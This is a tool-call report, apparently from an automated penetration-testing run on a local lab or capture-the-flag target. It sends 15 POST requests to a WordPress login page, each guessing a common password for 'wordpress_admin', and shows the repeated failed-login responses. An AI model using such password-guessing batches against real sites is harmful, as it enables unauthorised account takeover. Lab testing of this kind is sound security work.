# Tool Call Report: batch_do_http_request

## Basic Info

- **Tool**: batch_do_http_request
- **Task**: 1-4
- **Identifier**: http_brute_wp_login_extended
- **Call ID**: 3EMr7F5skRcSeDockgUF8KKaHYx

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
base-url: http://127.0.0.1:32799
body: |-
    log=wordpress_admin&pwd=letmein&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=welcome&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=monkey&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=dragon&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=master&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=abc123&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=trustno1&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=iloveyou&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=sunshine&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=princess&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=football&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=shadow&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=michael&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=wordpress&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
    log=wordpress_admin&pwd=melodicmayhem&wp-submit=Log+In&redirect_to=%2Findex.php%2Fwp-admin%2F&testcookie=1
concurrent: 1
content-type: application/x-www-form-urlencoded
delay-seconds: 0.1
exclude-code: ""
https: auto
keyword: flag
max-body-size: 2048
method: POST
paths: |-
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
    /wp-login.php
redirect-times: 0
regexp-match: flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR
timeout: 8
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] === Batch HTTP Request Tool ===
[info] Total paths to test: 15
[info] Concurrency: 1, Delay: 0.10s, Timeout: 8s
[info] Delay specified, forcing sequential execution (concurrent=1)
[info] Starting sequential batch requests...
[info] [1/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [2/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [3/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [4/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [5/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [6/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [7/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [8/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [9/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [10/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [11/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [12/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [13/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [14/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] [15/15] /wp-login.php -> Status: 200, Size: 13885 bytes
[info] === Batch Request Summary ===
[info] Total: 15, Success: 15, Filtered: 0, Errors: 0
[info] Request #1: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #1: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #1: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #1: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #1: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #1: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #1: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #1: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #2: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #2: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #2: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #2: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #2: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #2: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #2: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #2: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #3: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #3: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #3: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #3: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #3: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #3: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #3: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #3: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #4: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #4: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #4: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #4: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #4: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #4: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #4: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #4: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #5: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #5: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #5: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #5: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #5: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #5: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #5: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #5: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #6: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #6: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #6: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #6: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #6: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #6: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #6: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #6: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #7: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #7: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #7: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #7: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #7: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #7: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #7: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #7: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #8: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #8: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #8: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #8: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #8: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #8: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #8: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #8: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #9: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #9: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #9: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #9: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #9: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #9: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #9: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #9: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #10: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #10: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #10: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #10: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #10: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #10: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #10: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #10: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #11: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #11: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #11: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #11: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #11: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #11: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #11: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #11: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #12: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #12: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #12: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #12: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #12: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #12: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #12: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #12: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #13: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #13: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #13: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #13: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #13: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #13: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #13: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #13: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #14: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #14: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #14: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #14: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #14: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #14: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #14: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #14: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #15: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #15: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #15: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #15: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #15: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #15: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #15: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Request #15: Found regexp 'flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR' in response
[info] Results saved to: /home/djx/yakit-projects/temp/batch-http-results-2733491223.txt
[info] === Batch HTTP Request Results ===
Total Requests: 15
Successful: 15
Filtered: 0
Errors: 0

--- Request #1 ---
Path: /wp-login.php
Status: 200
Size: 13885 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:11:49 GMT
Server: Apache/2.4.41 (Ubuntu)
Expires: Wed, 11 Jan 1984 05:00:00 GMT
Cache-Control: no-cache, must-revalidate, max-age=0, no-store, private
Set-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly
X-Frame-Options: SAMEORIGIN
Content-Security-Policy: frame-ancestors 'self';
Referrer-Policy: strict-origin-when-cross-origin
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 13864

<!DOCTYPE html>
	<html lang="en-US">
	<head>
	<meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
	<title>Log In &lsaquo; MELODIC MAYHEM &#8212; WordPress</title>
	<meta name='robots' content='noindex, nofollow, noarchive' />
<link rel='stylesheet' id='dashicons-css' href='http://127.0.0.1:32799/wp-includes/css/dashicons.min.css?ver=7.0' media='all' />
<link rel='stylesheet' id='buttons-css' href='http://127.0.0.1:32799/wp-includes/css/buttons.min.css?ver=7.0' media='all' />
<link rel='stylesheet' id='forms-css' href='http://127.0.0.1:32799/wp-admin/css/forms.min.css?ver=7.0' media='all' />
<link rel='stylesheet' id='l10n-css' href='http://127.0.0.1:32799/wp-admin/css/l10n.min.css?ver=7.0' media='all' />
<link rel='stylesheet' id='wp-base-styles-css' href='http://127.0.0.1:32799/wp-includes/css/dist/base-styles/admin-schemes.min.css?ver=7.0' media='all' />
<link rel='stylesheet' id='login-css' href='http://127.0.0.1:32799/wp-admin/css/login.min.css?ver=7.0' media='all' />
	<meta name='referrer' content='strict-origin-when-cross-origin' />
		<meta name="viewport" content="width=device-width, initial-scale=1.0" />
		</head>
	<body class="login no-js login-action-login wp-core-ui admin-color-modern locale-en-us">
	<script>
document.body.className = document.body.className.replace('no-js','js');
</script>

				<h1 class="screen-reader-text">Log In</h1>
			<div id="login">
		<h1 role="presentation" class="wp-login-logo"><a href="https://wordpress.org/">Powered by WordPress</a></h1>
	<div id="login_error" class="notice not
... (truncated)

Regexp Match [flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR]:
  19 | 	<meta name='robots' content='noindex, nofollow, noarchive' />
  20 | <link rel='stylesheet' id='dashicons-css' href='http://127.0.0.1:32799/wp-includes/css/dashicons.min.css?ver=7.0' media='all' />
  21 | <link rel='stylesheet' id='buttons-css' href='http://127.0.0.1:32799/wp-includes/css/buttons.min.css?ver=7.0' media='all' />
  22 > <link rel='stylesheet' id='forms-css' href='http://127.0.0.1:32799/wp-admin/css/forms.min.css?ver=7.0' media='all' />
                                                                           ^~~~~~~~~                                        
  23 | <link rel='stylesheet' id='l10n-css' href='http://127.0.0.1:32799/wp-admin/css/l10n.min.css?ver=7.0' media='all' />
  24 | <link rel='stylesheet' id='wp-base-styles-css' href='http://127.0.0.1:32799/wp-includes/css/dist/base-styles/admin-schemes.min.css?ver=7.0' media='all' />
  25 | <link rel='stylesheet' id='login-css' href='http://127.0.0.1:32799/wp-admin/css/login.min.css?ver=7.0' media='all' />


Regexp Match [flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR]:
  20 | <link rel='stylesheet' id='dashicons-css' href='http://127.0.0.1:32799/wp-includes/css/dashicons.min.css?ver=7.0' media='all' />
  21 | <link rel='stylesheet' id='buttons-css' href='http://127.0.0.1:32799/wp-includes/css/buttons.min.css?ver=7.0' media='all' />
  22 | <link rel='stylesheet' id='forms-css' href='http://127.0.0.1:32799/wp-admin/css/forms.min.css?ver=7.0' media='all' />
  23 > <link rel='stylesheet' id='l10n-css' href='http://127.0.0.1:32799/wp-admin/css/l10n.min.css?ver=7.0' media='all' />
                                                                          ^~~~~~~~~                                       
  24 | <link rel='stylesheet' id='wp-base-styles-css' href='http://127.0.0.1:32799/wp-includes/css/dist/base-styles/admin-schemes.min.css?ver=7.0' media='all' />
  25 | <link rel='stylesheet' id='login-css' href='http://127.0.0.1:32799/wp-admin/css/login.min.css?ver=7.0' media='all' />
  26 | 	<meta name='referrer' content='strict-origin-when-cross-origin' />


Regexp Match [flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR]:
  22 | <link rel='stylesheet' id='forms-css' href='http://127.0.0.1:32799/wp-admin/css/forms.min.css?ver=7.0' media='all' />
  23 | <link rel='stylesheet' id='l10n-css' href='http://127.0.0.1:32799/wp-admin/css/l10n.min.css?ver=7.0' media='all' />
  24 | <link rel='stylesheet' id='wp-base-styles-css' href='http://127.0.0.1:32799/wp-includes/css/dist/base-styles/admin-schemes.min.css?ver=7.0' media='all' />
  25 > <link rel='stylesheet' id='login-css' href='http://127.0.0.1:32799/wp-admin/css/login.min.css?ver=7.0' media='all' />
                                                                           ^~~~~~~~~                                        
  26 | 	<meta name='referrer' content='strict-origin-when-cross-origin' />
  27 | 		<meta name="viewport" content="width=device-width, initial-scale=1.0" />
  28 | 		</head>


Regexp Match [flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR]:
  53 | 						<p class="forgetmenot"><input name="rememberme" type="checkbox" id="rememberme" value="forever"  /> <label for="rememberme">Remember Me</label></p>
  54 | 			<p class="submit">
  55 | 				<input type="submit" name="wp-submit" id="wp-submit" class="button button-primary button-large" value="Log In" />
  56 > 									<input type="hidden" name="redirect_to" value="/index.php/wp-admin/" />
                                                                           ^~~~~~~~~   
  57 | 									<input type="hidden" name="testcookie" value="1" />
  58 | 			</p>
  59 | 		</form>


Regexp Match [flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR]:
  87 | wp.apiFetch.nonceMiddleware = wp.apiFetch.createNonceMiddleware( "901ffd0f31" );
  88 | wp.apiFetch.use( wp.apiFetch.nonceMiddleware );
  89 | wp.apiFetch.use( wp.apiFetch.mediaUploadMiddleware );
  90 > wp.apiFetch.nonceEndpoint = "http://127.0.0.1:32799/wp-admin/admin-ajax.php?action=rest-nonce";
                                                            ^~~~~~~~~                                 
  91 | //# sourceURL=wp-api-fetch-js-after
  92 | </script>
  93 | <script id="wp-blob-js" src="http://127.0.0.1:32799/wp-includes/js/dist/blob.min.js?ver=198af75fe06d924090d8"></script>


Regexp Match [flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR]:
 164 | var pwsL10n = {"unknown":"Password strength unknown","short":"Very weak","bad":"Weak","good":"Medium","strong":"Strong","mismatch":"Mismatch"};
 165 | //# sourceURL=password-strength-meter-js-extra
 166 | </script>
 167 > <script id="password-strength-meter-js" src="http://127.0.0.1:32799/wp-admin/js/password-strength-meter.min.js?ver=7.0"></script>
                                                                            ^~~~~~~~~                                                   
 168 | <script id="underscore-js" src="http://127.0.0.1:32799/wp-includes/js/underscore.min.js?ver=1.13.8"></script>
 169 | <script id="wp-util-js-extra">
 170 | var _wpUtilSettings = {"ajax":{"url":"/wp-admin/admin-ajax.php"}};


Regexp Match [flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR]:
 167 | <script id="password-strength-meter-js" src="http://127.0.0.1:32799/wp-admin/js/password-strength-meter.min.js?ver=7.0"></script>
 168 | <script id="underscore-js" src="http://127.0.0.1:32799/wp-includes/js/underscore.min.js?ver=1.13.8"></script>
 169 | <script id="wp-util-js-extra">
 170 > var _wpUtilSettings = {"ajax":{"url":"/wp-admin/admin-ajax.php"}};
                                               ^~~~~~~~~                 
 171 | //# sourceURL=wp-util-js-extra
 172 | </script>
 173 | <script id="wp-util-js" src="http://127.0.0.1:32799/wp-includes/js/wp-util.min.js?ver=7.0"></script>


Regexp Match [flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR]:
 175 | var userProfileL10n = {"user_id":"0","nonce":"d5b7a8f4e9"};
 176 | //# sourceURL=user-profile-js-extra
 177 | </script>
 178 > <script id="user-profile-js" src="http://127.0.0.1:32799/wp-admin/js/user-profile.min.js?ver=7.0"></script>
                                                                 ^~~~~~~~~                                        
 179 | 	</body>
 180 | 	</html>
 181 | 	


--- Request #2 ---
Path: /wp-login.php
Status: 200
Size: 13885 bytes
HTTPS: false
Response (truncated to 2048 bytes):
HTTP/1.1 200 OK
Date: Thu, 28 May 2026 20:11:49 GMT
Server: Apache/2.4.41 (Ubuntu)
Expires: Wed, 11 Jan 1984 05:00:00 GMT
Cache-Control: no-cache, must-revalidate, max-age=0, no-store, private
Set-Cookie: wordpress_test_cookie=WP%20Cookie%20check; path=/; HttpOnly
X-Frame-Options: SAMEORIGIN
Content-Security-Policy: frame-ancestors 'self';
Referrer-Policy: strict-origin-when-cross-origin
Vary: Accept-Encoding
Content-Type: text/html; charset=UTF-8
Content-Length: 13864

<!DOCTYPE html>
	<html lang="en-US">
	<head>
	<meta http-equiv="Content-Type" content="text/html; charset=UTF-8" />
	<title>Log In &lsaquo; MELODIC MAYHEM &#8212; WordPress</title>
	<meta name='robots' content='noindex, nofollow, noarchive' />
<link rel='stylesheet' id='dashicons-css' href='http://127.0.0.1:32799/wp-includes/css/dashicons.min.css?ver=7.0' media='all' />
<link rel='stylesheet' id='buttons-css' href='http://127.0.0.1:32799/wp-includes/css/buttons.min.css?ver=7.0' media='all' />
<link rel='stylesheet' id='forms-css' href='http://127.0.0.1:32799/wp-admin/css/forms.min.css?ver=7.0' media='all' />
<link rel='stylesheet' id='l10n-css' href='http://127.0.0.1:32799/wp-admin/css/l10n.min.css?ver=7.0' media='all' />
<link rel='stylesheet' id='wp-base-styles-css' href='http://127.0.0.1:32799/wp-includes/css/dist/base-styles/admin-schemes.min.css?ver=7.0' media='all' />
<link rel='stylesheet' id='login-css' href='http://127.0.0.1:32799/wp-admin/css/login.min.css?ver=7.0' media='all' />
	<meta name='referrer' content='strict-origin-when-cross-origin' />
		<meta name="viewport" content="width=device-width, initial-scale=1.0" />
		</head>
	<body class="login no-js login-action-login wp-core-ui admin-color-modern locale-en-us">
	<script>
document.body.className = document.body.className.replace('no-js','js');
</script>

				<h1 class="screen-reader-text">Log In</h1>
			<div id="login">
		<h1 role="presentation" class="wp-login-logo"><a href="https://wordpress.org/">Powered by WordPress</a></h1>
	<div id="login_error" class="notice not
... (truncated)

Regexp Match [flag\{[^}]+\}|dashboard|admin-bar|wp-admin|incorrect|invalid|ERROR]:
  19 | 	<meta name='robots' content='noindex, nofollow, noarchive' />
  20 | <link rel='stylesheet' id='dashicons-css' href='http://127.0.0.1:32799/wp-includes/css/dashicons.min.css?ver=7.0' media='all' />
  21 | <link rel='stylesheet' id='buttons-css' href='http://127.0.0.1:32799/wp-includes/css/buttons.min.css?ver=7.0' media='all' />
  22 > <link rel='stylesheet' id='forms-css' href='http://127.0.0.1:32799/wp-admin/css/forms.min.css?ver=7.0' media='all' />
                                                                           ^~~~~~~~~                                        
